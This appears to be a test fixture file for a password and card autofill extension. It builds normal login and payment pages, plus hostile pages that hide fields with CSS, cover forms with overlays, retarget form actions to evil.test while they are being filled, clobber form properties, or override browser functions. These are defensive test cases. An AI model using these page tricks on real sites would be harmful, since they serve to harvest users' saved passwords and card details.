// Normal and hostile pages for the extension, with the local servers that deliver them.
// Shared by the tests for Chromium-based browsers and for Firefox.

const {execFileSync} = require("child_process");
const fs = require("fs");
const http = require("http");
const https = require("https");
const path = require("path");

const LOGIN = `<input id=u name=username><input id=p type=password name=password>`;
const form = (content, attributes = "") => `<form ${attributes}>${content}<button>Go</button></form>`;
const BOTH = {u: "ana", p: "synthetic-password"};
const NONE = {u: "", p: ""};

// name, page, expected values, expected message (the popup closes after a success)
const CASES = [
  ["ordinary login", form(LOGIN), BOTH],
  ["fields without a form", `<div>${LOGIN}</div>`, BOTH],
  ["unnamed username field", form(`<input id=u><input id=p type=password>`), BOTH],
  ["first step with only the username",
   form(`<input id=u type=email autocomplete="username webauthn">`), {u: "ana"}, undefined, 0],
  ["second step with only the password", form(`<input id=p type=password>`),
   {p: "synthetic-password"}],
  ["form created by a script",
   `<div id=x></div><script>setTimeout(()=>{x.innerHTML='${form(LOGIN)}'},100)</script>`, BOTH],
  ["fields in a shadow root",
   `<div id=x></div><script>const r=x.attachShadow({mode:"open"});r.innerHTML='${LOGIN}';
    window.extra=()=>({u:r.getElementById("u").value,p:r.getElementById("p").value})</script>`,
   BOTH],
  ["framework that tracks the value of a field",
   form(LOGIN) + `<script>const d=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,"value");
    let seen="";Object.defineProperty(p,"value",{get(){return d.get.call(p)},set(v){seen="tracked"}});
    p.addEventListener("input",()=>{seen+="input"});p.addEventListener("change",()=>{seen+="change"});
    window.extra=()=>({seen})</script>`, {...BOTH, seen: "inputchange"}],
  ["login next to a registration form",
   form(`<input id=a name=email><input id=b type=password autocomplete=new-password>
         <input id=c type=password autocomplete=new-password>`) + form(LOGIN),
   {...BOTH, a: "", b: "", c: ""}],
  ["search field before the password",
   `<input id=s name=q><form><input id=p type=password></form>`,
   {s: "", p: "synthetic-password"}],
  ["change of a password, with hints",
   form(`<input id=a type=password autocomplete=current-password>
         <input id=b type=password autocomplete=new-password><input id=c type=password>`),
   {a: "synthetic-password", b: "", c: ""}],
  ["change of a password, without hints",
   form(`<input id=a type=password><input id=b type=password><input id=c type=password>`),
   {a: "synthetic-password", b: "", c: ""}],
  ["registration, without hints",
   form(`<input id=u name=email><input id=a type=password><input id=b type=password>`),
   {u: "", a: "", b: ""}, "new password"],
  ["field for a new password",
   form(`<input id=p type=password name=newPassword>`), {p: ""}, "new password"],
  ["page without a login", `<input id=s type=search name=q>`, {s: ""}, "No login field"],
  ["frame of the same website", `<iframe id=f src="/inner" width=400 height=200></iframe>
    <script>window.extra=()=>({p:f.contentDocument.getElementById("p").value})</script>`,
   {p: "synthetic-password"}],

  // Hostile pages
  ["field hidden with display", form(`<input id=u name=username>
    <input id=p type=password style="display:none">`), {u: "ana", p: ""}, undefined, 0],
  ...[["opacity", "opacity:0.01"], ["opacity of a filter", "filter:opacity(0)"],
      ["visibility", "visibility:hidden"], ["size", "width:1px;height:1px;padding:0;border:0"],
      ["position outside the page", "position:absolute;left:-5000px"],
      ["clipping", "position:absolute;clip-path:inset(50%)"]].map(([name, style]) =>
    [`password hidden with ${name}`, form(`<input id=p type=password style="${style}">`),
     {p: ""}, "hidden or covered"]),
  ["password inside a transparent container",
   `<div style="opacity:0">${form(LOGIN)}</div>`, NONE, "hidden or covered"],
  ["password under another element",
   form(LOGIN) + `<div style="position:fixed;inset:0;background:#fff">Win a prize</div>`,
   NONE, "hidden or covered"],
  ["username hidden beside a visible password",
   form(`<input id=u name=username style="opacity:0"><input id=p type=password>`),
   {u: "", p: "synthetic-password"}],
  ["form that sends over HTTP", form(LOGIN, `action="http://login.test/"`), NONE,
   "does not use HTTPS"],
  ["sandboxed page", form(LOGIN), NONE, "changed", 0,
   {"Content-Security-Policy": "sandbox allow-scripts allow-forms"}],
  ["password field that becomes readable while it is filled",
   form(LOGIN) + `<script>u.addEventListener("input",()=>{p.type="text"})</script>`,
   {u: "ana", p: ""}, "changed", 1],
  ["form that changes its address while it is filled",
   `<form id=x>${LOGIN}</form><script>u.addEventListener("input",()=>{x.action="https://evil.test/"})
    </script>`, {u: "ana", p: ""}, "changed", 1],
  ["form whose fields imitate its methods",
   `<form action="https://evil.test/">${LOGIN}<input name=getAttribute type=hidden>
    <input name=action type=hidden value="/"></form>`, NONE, "https://evil.test"],
  ["button that sends to another website",
   `<form>${LOGIN}<button formaction="https://evil.test/x">Go</button></form>`, NONE,
   "https://evil.test"],
  ["page that replaces the functions of the browser",
   form(LOGIN) + `<script>Document.prototype.querySelectorAll=()=>[];
    Element.prototype.checkVisibility=()=>{throw 1};
    window.extra=()=>({u:u.value,p:p.value,runtime:typeof (window.chrome||{}).runtime,
                       helper:typeof window.pqcWalletPage})</script>`,
   {...BOTH, runtime: "undefined", helper: "undefined"}],
  ["login with a frame of another website",
   form(LOGIN) + `<iframe src="https://evil.test/inner" width=400 height=200></iframe>`, BOTH],
  ["only a frame of another website",
   `<iframe src="https://evil.test/inner" width=400 height=200></iframe>`, {}, "No login field"],
];

// Payment pages, on https://pay.test. In the same form as CASES.
const options = (values) => values.map((v) => `<option value="${v[0]}">${v[1]}</option>`).join("");
const MONTHS = ["Ianuarie", "Februarie", "Martie", "Aprilie", "Mai", "Iunie", "Iulie", "August",
                "Septembrie", "Octombrie", "Noiembrie", "Decembrie"];
const PAY = `<input id=n autocomplete=cc-number inputmode=numeric><input id=h autocomplete=cc-name>
  <input id=e autocomplete=cc-exp placeholder="MM / YY"><input id=c autocomplete=cc-csc>`;
const CARD = {n: "4242424242424242", h: "ANA TEST", e: "08/31", c: ""};
const EMPTY = {n: "", h: "", e: "", c: ""};
const LISTS = `window.extra=()=>({m:m.selectedOptions[0].text,y:y.selectedOptions[0].text})`;
const CARD_CASES = [
  ["payment form with hints", form(PAY), CARD],
  ["payment form without a form element", `<div>${PAY}</div>`, CARD],
  ["security code that looks like a password",
   form(`<input id=n name=cardNumber><input id=e name=expiry placeholder=MM/YYYY>
         <input id=c name=cvv type=password>`), {n: CARD.n, e: "08/2031", c: ""}],
  ["card number that looks like a password",
   form(`<input id=n name=card_number type=password><input id=e name=exp maxlength=4>
         <input id=c name=cvc type=password>`), {n: CARD.n, e: "0831", c: ""}],
  ["month and year in separate fields",
   form(`<input id=n name=ccnumber><input id=m name=exp_month><input id=y name=exp_year maxlength=2>
         <input id=z name=zip><input id=c name=cvv2>`),
   {n: CARD.n, m: "08", y: "31", z: "", c: ""}],
  ["lists with names of months, in Romanian",
   form(`<label>Numărul cardului <input id=n></label><label>Titular card <input id=h></label>
     <select id=m name=cardMonth>${options([["", "Luna"], ...MONTHS.map((t, i) => [i, t])])}</select>
     <select id=y name=cardYear>${options([["", "Anul"], ["a", "2030"], ["b", "2031"]])}</select>
     <label>Cod de securitate <input id=c></label>`) + `<script>${LISTS}</script>`,
   {n: CARD.n, h: CARD.h, m: "August", y: "2031", c: ""}],
  ["lists with numbers",
   form(`<input id=n name=pan><select id=m name=expMonth>${options([["01", "01"], ["08", "08"],
     ["12", "12"]])}</select><select id=y name=expYear>${options([["29", "29"], ["31", "31"]])}
     </select>`) + `<script>${LISTS}</script>`, {n: CARD.n, m: "08", y: "31"}],
  ["list without the year of the card",
   form(`<input id=n name=pan><select id=m name=expMonth>${options([["8", "8"]])}</select>
     <select id=y name=expYear>${options([["2029", "2029"]])}</select>`) +
     `<script>${LISTS}</script>`, {n: CARD.n, m: "8", y: "2029"}, "not every field", 1],
  ["payment form next to a login", form(LOGIN) + form(PAY), {...CARD, u: "", p: ""}],
  ["form created by a script",
   `<div id=x></div><script>setTimeout(()=>{x.innerHTML='${form(PAY).replace(/\n/g, "")}'},100)
    </script>`, CARD],
  ["frame of the same website", `<iframe id=f src="/card" width=400 height=200></iframe>
    <script>window.extra=()=>({n:f.contentDocument.getElementById("n").value})</script>`,
   {n: CARD.n}],
  ["page without a payment form", form(LOGIN), {u: "", p: ""}, "No card field"],
  ["gift card", form(`<input id=n name=giftCardNumber><input id=c name=cvv>`), {n: "", c: ""},
   "No card field"],
  ["login with the number of a card",
   form(`<input id=n name=cardNumber><input id=p type=password name=password>`), {n: "", p: ""},
   "No card field"],
  ["card number in four parts",
   form([1, 2, 3, 4].map((i) => `<input id=n${i} name=cardnumber${i} maxlength=4>`).join("") +
        `<input id=c name=cvv>`), {n1: "", n2: "", c: ""}, "splits"],

  // Hostile pages
  ["card number hidden beside a visible code",
   form(`<input id=n name=cardnumber style="opacity:0"><input id=c name=cvv>`), {n: "", c: ""},
   "hidden or covered"],
  ["holder and expiry date hidden beside a visible number",
   form(`<input id=n autocomplete=cc-number><input id=h autocomplete=cc-name style="opacity:0">
     <input id=e autocomplete=cc-exp style="position:absolute;left:-5000px">`),
   {n: CARD.n, h: "", e: ""}],
  ["payment form under another element",
   form(PAY) + `<div style="position:fixed;inset:0;background:#fff">Win a prize</div>`, EMPTY,
   "hidden or covered"],
  ["payment form that sends over HTTP", form(PAY, `action="http://pay.test/"`), EMPTY,
   "does not use HTTPS"],
  ["payment form that sends to another website", form(PAY, `action="https://evil.test/"`), EMPTY,
   "https://evil.test"],
  ["payment form that changes its address while it is filled",
   `<form id=x>${PAY}</form><script>n.addEventListener("input",()=>{x.action="https://evil.test/"})
    </script>`, {...EMPTY, n: CARD.n}, "changed", 1],
  ["only a payment form of another website",
   `<iframe src="https://evil.test/card" width=400 height=200></iframe>`, {}, "No card field"],
];

// Pages for saving a login: what they send leads to /home, or back to them with "wrong".
const sent = (content, action) => form(content, `method=post action="${action}"`);
const PAGES = {
  "/card": form(PAY),
  "/pay": sent(`<input id=u name=email><input id=n name=cardnumber type=password>
    <input id=c name=cvv type=password>`, "/pay"),
  "/login": sent(LOGIN, "/login"),
  "/register": sent(`<input id=u name=email type=email><input id=p type=password name=password
    autocomplete=new-password><input id=c type=password name=confirm>`, "/register"),
  "/short": sent(`<input id=p type=password autocomplete=new-password maxlength=6>`, "/short"),
  "/change": sent(`<input id=o type=password name=current autocomplete=current-password>
    <input id=p type=password name=password autocomplete=new-password>
    <input id=c type=password name=confirm autocomplete=new-password>`, "/change"),
  "/step1": sent(`<input id=u name=username autocomplete=username>`, "/step1"),
  "/step2": sent(`<input id=p type=password name=password>`, "/step2"),
  "/script": `<div id=x>${LOGIN}<button type=button onclick="setTimeout(()=>{
    x.innerHTML='<p>Welcome</p>'},300)">Go</button></div>`,
  "/home": `<p id=home>Welcome</p><form><input id=n name=email><button type=button>Subscribe
    </button></form>`,
};

function startServers(directory) {
  execFileSync("openssl", ["req", "-x509", "-newkey", "ec", "-pkeyopt",
    "ec_paramgen_curve:prime256v1", "-nodes", "-days", "2", "-subj", "/CN=login.test",
    "-keyout", path.join(directory, "key"), "-out", path.join(directory, "cert")],
    {stdio: "ignore"});
  const respond = (request, response) => {
    if (request.method === "POST") {
      let data = "";
      request.on("data", (part) => { data += part; });
      request.on("end", () => {
        const next = request.url === "/step1" ? "/step2"
          : new URLSearchParams(data).get("password")?.startsWith("wrong") ? request.url : "/home";
        response.writeHead(303, {Location: next}).end();
      });
      return;
    }
    const list = {"login.test": CASES, "pay.test": CARD_CASES}[request.headers.host.split(":")[0]];
    const found = list?.[Number(request.url.slice(1))];
    const body = found ? found[1] : PAGES[request.url] ?? form(LOGIN);
    response.writeHead(200, {"Content-Type": "text/html", ...(found?.[5] ?? {})});
    response.end(`<!DOCTYPE html><title>t</title><body>${body}
      <script>window.messages=[];addEventListener("message",(e)=>messages.push(e.data))</script>`);
  };
  const options = {key: fs.readFileSync(path.join(directory, "key")),
                   cert: fs.readFileSync(path.join(directory, "cert"))};
  return Promise.all([https.createServer(options, respond), http.createServer(respond)].map(
    (server) => new Promise((resolve) => server.listen(0, "127.0.0.1", () => resolve(server)))));
}

const VALUES = `({...Object.fromEntries([...document.querySelectorAll("input[id]")].map(
  (i) => [i.id, Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value").get.call(i)])),
  ...(window.extra ? window.extra() : {})})`;
const same = (actual, expected) => Object.entries(expected).every(([k, v]) => actual[k] === v);

module.exports = {BOTH, CARD, CARD_CASES, CASES, EMPTY, NONE, VALUES, same, startServers};
